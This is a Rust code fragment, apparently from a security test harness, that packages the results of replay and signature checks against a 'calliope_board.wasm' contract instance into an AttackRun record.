        target: format!("calliope_board.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &inst,
            json!({
                "fresh_instance": fresh,
                "node": node,
                "pins_after_sequence": replay_pins,
                "old_pin_replay_ignored": replay_ignored,
                "older_pin_rejected": older_rejected,
                "equal_at_ms_commutative_to_true": eq_commutative,
                "equal_at_ms_orders": eq_results,
                "zero_sig_pin_dropped": zero_sig_dropped,
                "control_holds": control_holds,
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}
